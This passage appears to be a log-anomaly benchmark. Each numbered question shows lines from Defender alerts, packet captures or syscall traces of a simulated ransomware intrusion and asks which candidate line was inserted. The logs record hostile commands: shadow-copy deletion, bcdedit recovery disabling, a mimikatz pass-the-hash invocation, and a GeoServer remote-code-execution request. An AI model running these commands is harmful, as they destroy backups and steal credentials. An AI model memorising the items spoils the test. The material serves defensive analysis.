    {"alert_name": "Suspicious WMI process creation", "alert_node_id": "145", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11t.vnevado.alpineskihouse.co", "description": "Suspicious WMI process creation was observed on the machine. Malware frequently use WMI to spawn new processes, breaking process trees and further infecting a machine.", "display_name": "Suspicious WMI process creation", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win11t\", \"e5799261-6720-4297-961e-bd9ca4275033\"], \"process\": [\"vssblatemp.exe\", \"get-userprttoken.ps1\", \"88__2024-06-20t09:29:42.3927529z__curl http://vectorsandarrows.com\", \"1900__2024-06-20t09:29:40.8785892z__vssblatemp.exe delete shadows /all\", \"3464__2024-06-20t09:29:37.8767978z__bcdedit /set recoveryenabled no\", \"3364__2024-06-20t09:29:39.8123894z__bcdedit /set bootstatuspolicy ignoreallfailures\", \"6280__2024-06-20t09:29:43.9198085z__powershell -file c:\\\\scripts\\\\get-userprttoken.ps1\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "Me ...[truncated]

**A:** `{"alert_name": "Possible compromised user account delivering ransomware-related files", "alert_node_id": "41", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11u.vnevado.alpineskihouse.co", "description": "A user account was observed dropping a ransomware-related file on several devices. An attacker may have compromised the said user account to move laterally across the network and infect as many devices with ransomware as possible. Automated remediation action may be taken to disable the account.", "display_name": "Possible compromised user account delivering ransomware-related files", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\", \"S-0-6-5\"], \"file\": [\"kiters.7z\", \"kiters.7z.lockbit\", \"syncretic.7z\", \"syncretic.7z.lockbit\", \"get-userprttoken.ps1\", \"ponceau.7z\", \"ponceau.7z.lockbit\", \"earlap.doc\"], \"host\": [\"vnevado-win11u\", \"bc00e484-d0e5-4da4-9472-95568cccc07e\"], \"ip\": [\"99.83.111.100\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-2 ...[truncated]`

**B:** `{"vendor": "Microsoft", "time": "20/06/2024 9:10 AM", "status": "Resolved", "severity": "High", "provider": "MDATP", "product": "Microsoft Defender Advanced Threat Protection", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\", \"S-0-6-5\"], \"file\": [\"get-userprttoken.ps1\", \"characterical.zip\", \"characterical.zip.lockbit\"], \"host\": [\"vnevado-win11t\", \"e5799261-6720-4297-961e-bd9ca4275033\"], \"ip\": [\"99.83.111.100\"]}", "display_name": "Possible compromised user account delivering ransomware-related files", "description": "A user account was observed dropping a ransomware-related file on several devices. An attacker may have compromised the said user account to move laterally across the network and infect as many devices with ransomware as possible. Automated remediation action may be taken to disable the account.", "compromised_entity": "vnevado-win11t.vnevado.alpineskihouse.co", "alert_type": "WindowsDefenderAtp", "alert_node_id": "93", "alert_name": "Possible compromised user account delivering ransomware-related files"}`

Inserted: ____

## Question 23

Context lines (original):

    {"alert_name": "Command and Control behavior was blocked", "alert_node_id": "137", "alert_type": "WindowsDefenderAv", "compromised_entity": "vnevado-win10r.vnevado.alpineskihouse.co", "description": "Malware and unwanted software are undesirable applications that perform annoying, disruptive, or harmful actions on affected machines. Some of these undesirable applications can replicate and spread from one machine to another. Others are able to receive commands from remote attackers and perform activities associated with cyber attacks. A malware is considered active if it is found running on the machine or it already has persistence mechanisms in place. Active malware detections are assigned higher severity ratings. Because this malware was active, take precautionary measures and check for residual signs of infection.", "display_name": "Command and Control behavior was blocked", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win10r\", \"9d4887ba-0b69-47d6-89bc-9b32787f379e\"], \"process\": [\"1332__2024-06-20t09:10:52.7298237z__curl http://vectorsandarrows.com\"], ...[truncated]
    {"alert_name": "Ransomware behavior detected in the file system", "alert_node_id": "105", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11t.vnevado.alpineskihouse.co", "description": "Suspicious file system changes might indicate ransomware activity. This potential ransomware activity might be indicative of mass encryption of files by ransomware. For more information, read the Ransomware: A pervasive and ongoing threat Threat Analytics report: https://security.microsoft.com/threatanalytics3/05658b6c-dc62-496d-ad3c-c6a795a33c27/analystreport Also read the Activity Profile: Iranian MOIS operators opportunistically deploy limited-impact wiper in response to Israel-Hamas war Threat Analytics report: https://security.microsoft.com/threatanalytics3/c6674205-df28-453a-9e42-0010b7979bdd/overview?tid4b2462a4-bbee-495 ...[truncated]", "display_name": "Ransomware behavior detected in the file system", "entities": "{\"host\": [\"vnevado-win11t\", \"e5799261-6720-4297-961e-bd9ca4275033\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 09:34:37.301293+00:00", ...[truncated]
    {"alert_name": "Possible compromised user account delivering ransomware-related files", "alert_node_id": "41", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11u.vnevado.alpineskihouse.co", "description": "A user account was observed dropping a ransomware-related file on several devices. An attacker may have compromised the said user account to move laterally across the network and infect as many devices with ransomware as possible. Automated remediation action may be taken to disable the account.", "display_name": "Possible compromised user account delivering ransomware-related files", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\", \"S-0-6-5\"], \"file\": [\"kiters.7z\", \"kiters.7z.lockbit\", \"syncretic.7z\", \"syncretic.7z.lockbit\", \"get-userprttoken.ps1\", \"ponceau.7z\", \"ponceau.7z.lockbit\", \"earlap.doc\"], \"host\": [\"vnevado-win11u\", \"bc00e484-d0e5-4da4-9472-95568cccc07e\"], \"ip\": [\"99.83.111.100\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-2 ...[truncated]
    {"alert_name": "Ransomware payload remotely launched.", "alert_node_id": "112", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11u.vnevado.alpineskihouse.co", "description": "A ransomware payload was remotely launched on this device. Attackers might be attempting to encrypt content on this device, rendering it unusable to users. For more information, read the Threat Analytics report, Threat overview: Human-operated ransomware: https://security.microsoft.com/threatanalytics3/05658b6c-dc62-496d-ad3c-c6a795a33c27/analystreport", "display_name": "Ransomware payload remotely launched.", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win11u\", \"bc00e484-d0e5-4da4-9472-95568cccc07e\"], \"ip\": [\"99.83.111.100\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 09:32:01.895895+00:00", "vendor": "Microsoft"}
    {"alert_name": "Mimikatz credential theft tool", "alert_node_id": "55", "alert_type": "WindowsDefenderAv", "compromised_entity": "vnevado-win10v.vnevado.alpineskihouse.co", "description": "The Mimikatz hacktool was detected on this device. Mimikatz is a credential theft tool that can harvest plaintext passwords, password hashes, smartcard PINs, and Kerberos tickets. An attacker might be trying to harvest credentials to log into this or other devices on the network, by impersonating a valid user. For more information, read the Mimikatz tool profile Threat Analytics report: https://security.microsoft.com/threatanalytics3/51db19ab-081f-46f3-9fe1-3f5e5d2f8ee0/analystreport? and read the Actor profile: Storm-0875 Threat Analytics report https://security.microsoft.com/threatanalytics3/4f60801d-912e-4bcb-91b2-f46879c8a7 ...[truncated]", "display_name": "Mimikatz credential theft tool", "entities": "{\"file\": [\"mimilib.dll\"], \"host\": [\"vnevado-win10v\", \"4d8d23e9-a77d-4e33-9435-b8c457e57ca1\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 08:58:51.183291+00:00", "vendor": "Microsoft"}
    {"alert_name": "Ransomware payload remotely launched.", "alert_node_id": "134", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11t.vnevado.alpineskihouse.co", "description": "A ransomware payload was remotely launched on this device. Attackers might be attempting to encrypt content on this device, rendering it unusable to users. For more information, read the Threat Analytics report, Threat overview: Human-operated ransomware: https://security.microsoft.com/threatanalytics3/05658b6c-dc62-496d-ad3c-c6a795a33c27/analystreport", "display_name": "Ransomware payload remotely launched.", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win11t\", \"e5799261-6720-4297-961e-bd9ca4275033\"], \"ip\": [\"99.83.111.100\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 09:10:44.182747+00:00", "vendor": "Microsoft"}

**A:** `{"alert_name": "'[TACTIC_REDACTED]' malware was detected during lateral movement", "alert_node_id": "196", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11t.vnevado.alpineskihouse.co", "description": "'[TACTIC_REDACTED]' malware was detected on this device. An attacker might be attempting to move laterally to this device from another device on the network.", "display_name": "'[TACTIC_REDACTED]' malware was detected during lateral movement", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win11t\", \"e5799261-6720-4297-961e-bd9ca4275033\"], \"process\": [\"6894__2024-06-20t09:29:41.6873318z__curl https://go.microsoft.com/fwlink/?linkid=2132700\", \"curl\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "Medium", "status": "Resolved", "time": "2024-06-20 09:29:48.073102+00:00", "vendor": "Microsoft"}`

**B:** `{"alert_name": "Possible ransomware activity based on a known malicious extension", "alert_node_id": "146", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11u.vnevado.alpineskihouse.co", "description": "Numerous file system changes have been observed on the device. The changes involve appending a file extension that is known and observed in past ransomware incidents. This file system activity might be indicative of mass encryption of files by ransomware.", "display_name": "Possible ransomware activity based on a known malicious extension", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\", \"S-0-6-5\"], \"file\": [\"kiters.7z\", \"kiters.7z.lockbit\", \"syncretic.7z\", \"syncretic.7z.lockbit\", \"get-userprttoken.ps1\", \"ponceau.7z\", \"ponceau.7z.lockbit\", \"earlap.doc\"], \"host\": [\"vnevado-win11u\", \"bc00e484-d0e5-4da4-9472-95568cccc07e\"], \"ip\": [\"99.83.111.100\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 09:31:59.512161+00:00", "vendor": "Microsoft"}`

Inserted: ____

## Question 24

Context lines (original):


**A:** `{"frame.number": "36", "frame.time_epoch": "1736704993.560875000", "http.host": "192.168.123.3:8080", "http.request.method": "GET", "http.request.uri": "/geoserver/web/", "ip.dst": "192.168.123.3", "ip.src": "192.168.123.2"}`

**B:** `{"frame.number": "5790", "frame.time_epoch": "1736705590.295472000", "http.host": "192.168.123.3:8080", "http.request.method": "GET", "http.request.uri": "/geoserver/wfs?service=WFS&version=2.0.0&request=GetPropertyValue&typeNames=sf:archsites&valueReference=exec(java.lang.Runtime.getRuntime(),'touch%20/tmp/success1')", "ip.dst": "192.168.123.3", "ip.src": "192.168.123.2"}`

Inserted: ____

## Question 25

Context lines (original):

    {"alert_name": "Malicious credential theft tool execution detected", "alert_node_id": "161", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win10v.vnevado.alpineskihouse.co", "description": "A known credential theft tool execution command line was detected. Either the process itself or its command line indicated an intent to dump users' credentials, keys, plain-text passwords and more.", "display_name": "Malicious credential theft tool execution detected", "entities": "{\"account\": [\"tgs2z\", \"S-5-7-21-1843151660-3234030288-105586167-1422\", \"1d94aaf6-efe6-4e76-ad56-ffd7d1257bc1\"], \"host\": [\"vnevado-win10v\", \"4d8d23e9-a77d-4e33-9435-b8c457e57ca1\"], \"ip\": [\"107.224.99.179\"], \"process\": [\"mimikatz.exe\", \"3008__2024-06-20t09:03:30.2086323z__\\\"mimikatz.exe\\\" privilege::debug \\\"sekurlsa::pth /user:fk8mq /ntlm:96def1a633fc6790124d5f8fe21cc72b /domain:vnevado.alpineskihouse.co /run:..\\\\notepad.exe //vnevado-jumpv cmd.exe\\\"\", \"notepad.exe\", \"cmd.exe\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 09:03:33.011247+00:00", "v ...[truncated]
    {"alert_name": "Suspicious WMI process creation", "alert_node_id": "145", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11t.vnevado.alpineskihouse.co", "description": "Suspicious WMI process creation was observed on the machine. Malware frequently use WMI to spawn new processes, breaking process trees and further infecting a machine.", "display_name": "Suspicious WMI process creation", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win11t\", \"e5799261-6720-4297-961e-bd9ca4275033\"], \"process\": [\"vssblatemp.exe\", \"get-userprttoken.ps1\", \"88__2024-06-20t09:29:42.3927529z__curl http://vectorsandarrows.com\", \"1900__2024-06-20t09:29:40.8785892z__vssblatemp.exe delete shadows /all\", \"3464__2024-06-20t09:29:37.8767978z__bcdedit /set recoveryenabled no\", \"3364__2024-06-20t09:29:39.8123894z__bcdedit /set bootstatuspolicy ignoreallfailures\", \"6280__2024-06-20t09:29:43.9198085z__powershell -file c:\\\\scripts\\\\get-userprttoken.ps1\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "Me ...[truncated]
    {"alert_name": "Ransomware behavior detected in the file system", "alert_node_id": "105", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11t.vnevado.alpineskihouse.co", "description": "Suspicious file system changes might indicate ransomware activity. This potential ransomware activity might be indicative of mass encryption of files by ransomware. For more information, read the Ransomware: A pervasive and ongoing threat Threat Analytics report: https://security.microsoft.com/threatanalytics3/05658b6c-dc62-496d-ad3c-c6a795a33c27/analystreport Also read the Activity Profile: Iranian MOIS operators opportunistically deploy limited-impact wiper in response to Israel-Hamas war Threat Analytics report: https://security.microsoft.com/threatanalytics3/c6674205-df28-453a-9e42-0010b7979bdd/overview?tid4b2462a4-bbee-495 ...[truncated]", "display_name": "Ransomware behavior detected in the file system", "entities": "{\"host\": [\"vnevado-win11t\", \"e5799261-6720-4297-961e-bd9ca4275033\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 09:34:37.301293+00:00", ...[truncated]
    {"alert_name": "Manatee Tempest activity group", "alert_node_id": "0", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11u.vnevado.alpineskihouse.co", "description": "The actor that Microsoft tracks as Manatee Tempest is a Russia-based cybercriminal group that has been active since June 2014. It was notorious for one of its earliest malware lexpaigns – the Dridex banking trojan. Manatee Tempest is also one of the first groups to be sanctioned by the Office of Foreign Assets Control (OFAC) in 2019. Manatee Tempest’s tactics rely on a partnership with Mustard Tempest, an access broker that facilitates access to target networks. Manatee Tempest has been observed targeting organizations across a diverse array of industries with methods such as drive-by download, including malvertising and FakeUp ...[truncated]", "display_name": "Manatee Tempest activity group", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win11u\", \"bc00e484-d0e5-4da4-9472-95568cccc07e\"], \"ip\": [\"198.43.121.209\"], \"process\": [\"5572__2024-06-20t09:32:04.8002759z__curl ...[truncated]
    {"alert_name": "Potentially compromised assets exhibiting ransomware-like behavior", "alert_node_id": "100", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11u.vnevado.alpineskihouse.co", "description": "Potentially compromised assets are exhibiting ransomware-like behavior, impacting several devices. An attacker may be operating using the specified user account, IP, or device to move laterally across the network and infect as many devices as possible with ransomware. Automated remediation action might be taken to disable the account or device the attacker used.", "display_name": "Potentially compromised assets exhibiting ransomware-like behavior", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\", \"S-0-6-5\"], \"file\": [\"kiters.7z\", \"kiters.7z.lockbit\", \"syncretic.7z\", \"syncretic.7z.lockbit\", \"get-userprttoken.ps1\", \"ponceau.7z\", \"ponceau.7z.lockbit\", \"earlap.doc\"], \"host\": [\"vnevado-win11u\", \"bc00e484-d0e5-4da4-9472-95568cccc07e\"], \"ip\": [\"99.83.111.100\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP ...[truncated]
    {"alert_name": "Malicious credential theft tool execution detected", "alert_node_id": "129", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win10v.vnevado.alpineskihouse.co", "description": "A known credential theft tool execution command line was detected. Either the process itself or its command line indicated an intent to dump users' credentials, keys, plain-text passwords and more.", "display_name": "Malicious credential theft tool execution detected", "entities": "{\"account\": [\"tgs2z\", \"S-5-7-21-1843151660-3234030288-105586167-1422\", \"1d94aaf6-efe6-4e76-ad56-ffd7d1257bc1\"], \"host\": [\"vnevado-win10v\", \"4d8d23e9-a77d-4e33-9435-b8c457e57ca1\"], \"ip\": [\"107.224.99.179\"], \"process\": [\"mimikatz.exe\", \"notepad.exe\", \"cmd.exe\", \"6600__2024-06-20t09:05:15.5627318z__\\\"mimikatz.exe\\\" privilege::debug \\\"sekurlsa::pth /user:fk8mq /ntlm:96def1a633fc6790124d5f8fe21cc72b /domain:vnevado.alpineskihouse.co /run:..\\\\notepad.exe \\\\\\\\vnevado-jump cmd.exe\\\"\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 09:05:46.773866+00:00 ...[truncated]

**A:** `{"alert_name": "Suspicious remote activity", "alert_node_id": "107", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11t.vnevado.alpineskihouse.co", "description": "Suspicious activity initiated remotely was observed on this machine. This alert can flag attempts to initiate interactive sessions, modify files, pass WMI commands, create scheduled tasks, and other potentially malicious activities from a remote machine.", "display_name": "Suspicious remote activity", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\", \"S-0-6-5\"], \"host\": [\"vnevado-win11t\", \"e5799261-6720-4297-961e-bd9ca4275033\"], \"ip\": [\"99.83.111.100\"], \"process\": [\"vssblatemp.exe\", \"get-userprttoken.ps1\", \"88__2024-06-20t09:29:42.3927529z__curl http://vectorsandarrows.com\", \"1900__2024-06-20t09:29:40.8785892z__vssblatemp.exe delete shadows /all\", \"3464__2024-06-20t09:29:37.8767978z__bcdedit /set recoveryenabled no\", \"3364__2024-06-20t09:29:39.8123894z__bcdedit /set bootstatuspolicy ignoreallfailures\", \"6280__2024-06-20t09:29:43.9198085z__powershell -file c:\\\\scrip ...[trunc ...[truncated]`

**B:** `{"alert_name": "File backups were deleted", "alert_node_id": "183", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win10r.vnevado.alpineskihouse.co", "description": "All file snapshots and shadow copies have been deleted via WMI or VSSAdmin which is common during Ransomware infection. For more information, read the Activity Profile: Iranian MOIS operators opportunistically deploy limited-impact wiper in response to Israel-Hamas war Threat Analytics report: https://security.microsoft.com/threatanalytics3/c6674205-df28-453a-9e42-0010b7979bdd/overview?tid4b2462a4-bbee-495a-a0e1-f23ae524cc9c", "display_name": "File backups were deleted", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win10r\", \"9d4887ba-0b69-47d6-89bc-9b32787f379e\"], \"process\": [\"2835__2024-06-20t09:10:45.2826495z__vssadmin.exe list shadows\", \"vssadmin.exe\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 09:10:52.705970+00:00", "vendor": "Microsoft"}`

Inserted: ____

## Question 26

Context lines (original):

    {"frame.number": "14630", "frame.time_epoch": "1748624599.446557000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14822", "frame.time_epoch": "1748624604.480416000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14965", "frame.time_epoch": "1748624609.508802000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14936", "frame.time_epoch": "1748624608.498127000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14774", "frame.time_epoch": "1748624603.472898000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14882", "frame.time_epoch": "1748624607.490271000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}

**A:** `{"frame.number": "16057", "frame.time_epoch": "1748624647.028603000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}`

**B:** `{"frame.number": "14713", "frame.time_epoch": "1748624601.464125000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}`

Inserted: ____

## Question 27

Context lines (original):

    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166150701", "evt.num": 1242545, "evt.time": "15:16:32.166150701", "evt.type": "fstat", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166003992", "evt.num": 1242517, "evt.time": "15:16:32.166003992", "evt.type": "access", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166213553", "evt.num": 1242555, "evt.time": "15:16:32.166213553", "evt.type": "open", "fd.name": "/etc/ld.so.cache", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166067896", "evt.num": 1242526, "evt.time": "15:16:32.166067896", "evt.type": "read", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166123122", "evt.num": 1242537, "evt.time": "15:16:32.166123122", "evt.type": "close", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166141420", "evt.num": 1242541, "evt.time": "15:16:32.166141420", "evt.type": "open", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}

**A:** `{"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.207873999", "evt.num": 1242542, "evt.time": "15:16:32.207873999", "evt.type": "fstat", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "sh -c date", "proc.name": "sh"}`

**B:** `{"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166059687", "evt.num": 1242521, "evt.time": "15:16:32.166059687", "evt.type": "open", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}`

Inserted: ____

## Question 28

Context lines (original):

    {"frame.number": "14882", "frame.time_epoch": "1748624607.490271000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14630", "frame.time_epoch": "1748624599.446557000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14713", "frame.time_epoch": "1748624601.464125000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14965", "frame.time_epoch": "1748624609.508802000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14822", "frame.time_epoch": "1748624604.480416000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14774", "frame.time_epoch": "1748624603.472898000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}

**A:** `{"frame.number": "13644", "frame.time_epoch": "1748624557.891530000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}`

**B:** `{"frame.number": "14936", "frame.time_epoch": "1748624608.498127000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}`

Inserted: ____

## Question 29

Context lines (original):

    {"frame.number": "14882", "frame.time_epoch": "1748624607.490271000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14822", "frame.time_epoch": "1748624604.480416000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14936", "frame.time_epoch": "1748624608.498127000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14713", "frame.time_epoch": "1748624601.464125000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14774", "frame.time_epoch": "1748624603.472898000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}

**A:** `{"frame.number": "14965", "frame.time_epoch": "1748624609.508802000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}`

**B:** `{"frame.number": "14630", "frame.time_epoch": "1748624599.446557000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}`

Inserted: ____
